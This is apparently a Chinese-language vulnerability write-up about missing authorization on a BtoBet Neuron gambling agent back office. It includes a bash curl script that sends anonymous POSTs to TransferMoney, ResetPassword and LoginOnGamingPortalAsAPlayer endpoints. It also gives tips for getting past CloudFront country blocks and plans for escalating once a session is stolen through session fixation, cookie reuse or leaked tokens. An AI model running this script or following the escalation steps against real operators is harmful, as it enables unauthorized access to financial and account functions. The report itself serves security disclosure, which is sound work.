# BtoBet Neuron 代理后台 AffiliateController 缺 [Authorize]（资金/账号动作匿名可达）

## 结论

`agent.<operator-domain>`（ASP.NET MVC 5.2，IIS，CloudFront 前置）的 `AffiliateController`
**没有 [Authorize]，也没有 CSRF 令牌校验**。零 Cookie / 零 Token 的匿名 POST 直接进入业务逻辑并返回业务层响应：

| 端点 | 匿名响应（实测） | 说明 |
|---|---|---|
| POST `/Affiliate/TransferMoney` | 200 `{"success":false,"message":"[aff_AmountNotZero]"}` | 进入转账参数校验（Amount=0） |
| POST `/Affiliate/ConvertToPlayerCurrency` | 200 `89.3300`（100 USD→EUR） | 真实汇率计算，`EUR→XOF` 返回 `66327.101757528265980073883353` |
| POST `/Affiliate/TransferMoneyView` | 200 HTML `<form ... action="/Affiliate/TransferMoney">` | 字段 UserIdFrom/UserIdTo/Amount/PinWithdrawalEnabled/Comment |
| POST `/Affiliate/ManualDepositWithdrawalView` | 200 HTML，action=`/Affiliate/ManualDepositWithdrawal` | 存取款表单 |
| POST `/Affiliate/ChangePlayerParentView` | 200 HTML，action=`/Affiliate/ChangePlayerParent` | 改父级表单 |
| POST `/Affiliate/ResetPasswordView` | 200 HTML，action=`/Affiliate/ResetPassword` | 重置密码表单 |
| POST `/Affiliate/LoginOnGamingPortalAsAPlayer` | 200 `{"success":false,"message":"Value cannot be null.\r\nParameter name: source"}` | handler 已执行，匿名态上下文为 null |
| POST `/Affiliate/ManualDepositWithdrawal`、`/Affiliate/ResetPassword` | 550 / 54B `The custom error module does not recognize this error.` | handler 抛 .NET 异常，**不是**鉴权拦截 |
| GET `/zzqrand`（阴性对照） | 404 / 118B JSON | 路由不存在，与业务 200 可区分 |

全过程无 `Set-Cookie`、无 302→登录、无 401。受匿名态 Agent/Player 上下文为 null 所限，本次未真正改资金、未读到玩家数据，
属于「高危动作面对公网敞开、只差一个有效会话」。

同源缺陷参考：同站 `/Players/Index`、`/Home/main` 亦缺 [Authorize]（另条记录），属 Neuron MVC 后台控制器成批漏加鉴权的系统性缺陷。

## 前置条件

- 零账号、零 Cookie、零 Token、零 API Key。
- 直连 `agent.<operator-domain>.com:443`（链路 CloudFront → IIS/ASP.NET MVC 5.2）。
- 出口 IP 不被 CloudFront 按国家封锁；被封时返回 **403 + 约 986B "block access from your country"**，换出口 IP 重试。
- 本机有系统代理时必须 `--noproxy '*'`，并把浏览器 UA 带上。

## 复现脚本

```bash
#!/usr/bin/env bash
# BtoBet Neuron 代理后台 AffiliateController 缺 [Authorize] —— 匿名可达业务动作
# 用法: H=agent.example.com bash btobet_agent_unauth_affiliate.sh
set -u
H="${H:-agent.example.com}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

p(){ # $1=path $2=data $3=label
  echo "=== $3  POST $1"
  curl -sk --noproxy '*' -A "$UA" -X POST "https://$H$1" \
    -H 'X-Requested-With: XMLHttpRequest' \
    -H 'Content-Type: application/x-www-form-urlencoded; charset=UTF-8' \
    --data "$2" -w '\n--> %{http_code} %{size_download}B\n' | head -c 800
  echo
}

p /Affiliate/TransferMoney                 'UserIdFrom=999999998&UserIdTo=999999999&Amount=0&PinWithdrawalEnabled=False&Id=0' '转账（Amount=0 → 业务参数校验）'
p /Affiliate/ConvertToPlayerCurrency       'amount=100&currencyCodeFrom=USD&currencyCodeTo=EUR' '汇率换算（业务计算）'
p /Affiliate/TransferMoneyView             'userID=1' '转账表单'
p /Affiliate/ManualDepositWithdrawalView   'userID=1' '存取款表单'
p /Affiliate/ChangePlayerParentView        'userID=1' '改父级表单'
p /Affiliate/ResetPasswordView             'userID=1' '重置密码表单'
p /Affiliate/LoginOnGamingPortalAsAPlayer  'userID=1' '以玩家身份登录门户'

echo '=== 阴性对照 GET /zzqrand（期望 404 / 约 118B JSON）'
curl -sk --noproxy '*' -A "$UA" -H 'X-Requested-With: XMLHttpRequest' \
  "https://$H/zzqrand" -w '\n--> %{http_code} %{size_download}B\n' | head -c 300
echo

echo '=== 会话负控：是否下发 Set-Cookie（无输出=确为匿名）'
curl -sk --noproxy '*' -A "$UA" -D - -o /dev/null "https://$H/Affiliate/TransferMoneyView" \
  | grep -i '^set-cookie' || echo '[ok] 无 Set-Cookie'
```

## 判据矩阵

| 返回 | 含义 |
|---|---|
| 200 + `[aff_AmountNotZero]` | TransferMoney 进入业务层参数校验 ⇒ 无鉴权门 |
| 200 + 纯数字（89.3300 / 66327.10…） | 汇率换算真实执行 ⇒ 业务代码未被打断 |
| 200 + HTML `<form action="/Affiliate/…">` | 写接口 schema 对匿名暴露 |
| 200 + `Nullable object must have a value.` / `Value cannot be null. Parameter name: source` | handler 已执行，仅匿名态 Agent/Player 上下文为 null |
| 550 / 54B `The custom error module does not recognize this error.` | handler 抛 .NET 异常，**仍算已执行**，别误判为被拦 |
| 404 / 118B JSON | 路由不存在（阴性对照） |
| 403 + 986B country block | CloudFront 地域封锁，换出口 IP |

## 边界与后续

- 匿名态 `AgentId` / `PlayerId` 为 null，`ManualDepositWithdrawal`、`ResetPassword`、`ChangePlayerParent` 均抛异常，
  因此**未产生真实资金变更或玩家数据读取**；报告须把这个边界写清楚，不要夸大成「已可盗取资金」。
- 拿到任一有效 agent 会话（口令验证、会话固定、Cookie 复用、内部泄露的令牌）后，上述动作即可直接执行，
  届时按此顺序验证：`ConvertToPlayerCurrency` 建基线 → `ManualDepositWithdrawal` 用不存在的 UserId 做无副作用证明 →
  再评估真实资金路径。**禁止对真实玩家做写操作**。
- 同后台其他控制器按 `/Home/main` 泄露的 Controller/Action 清单逐个同法试探（本系列已有多个控制器确认缺失 [Authorize]）。

## 失败/误判常见原因

- 403 + 986B：CloudFront 国家封锁，换出口 IP，别写进结论。
- 302 → `/Account/Login`、`/Login`，或 401：该实例已正确加 [Authorize]（或补了全局 filter），换 agent/agents/bo/backoffice 等兄弟子域。
- 200 但正文是登录页 HTML：路由存在被前端跳转，看 `<title>` 再定性。
- 550 / 54B 自定义错误：不是被鉴权拦，是 handler 执行后抛异常（**最容易误判的一条**）。
- 本机系统代理导致 502/超时/HTML 错误页：`--noproxy '*'`，必要时 `--resolve <host>:443:<origin IP>` 钉源站。